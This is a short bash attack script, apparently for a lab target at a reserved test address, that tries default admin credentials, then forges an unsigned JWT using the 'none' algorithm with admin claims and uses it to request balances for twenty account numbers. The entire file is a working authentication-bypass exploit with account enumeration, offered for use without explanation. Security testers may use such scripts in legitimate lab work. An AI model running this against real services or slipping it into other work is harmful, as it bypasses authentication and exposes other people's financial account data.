#!/usr/bin/env bash
TARGET=${1:-192.0.2.141}
echo "[JWT-NoneAlg] Getting valid token..."
TOKEN=$(curl -s -X POST http://$TARGET:8083/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")
if [[ -z "$TOKEN" ]]; then echo "[WARN] Login failed, trying default creds"; TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwiaXNfYWRtaW4iOnRydWV9."; fi
echo "[JWT-NoneAlg] Forging none-algorithm token..."
HEADER=$(echo -n '{"typ":"JWT","alg":"none"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
PAYLOAD=$(echo -n '{"user_id":1,"username":"admin","is_admin":true}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
NONE_TOKEN="${HEADER}.${PAYLOAD}."
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{http_code} " -H "Authorization: Bearer $NONE_TOKEN" \
    "http://$TARGET:8083/api/check_balance?account_number=ACC00000$i"
done
echo ""
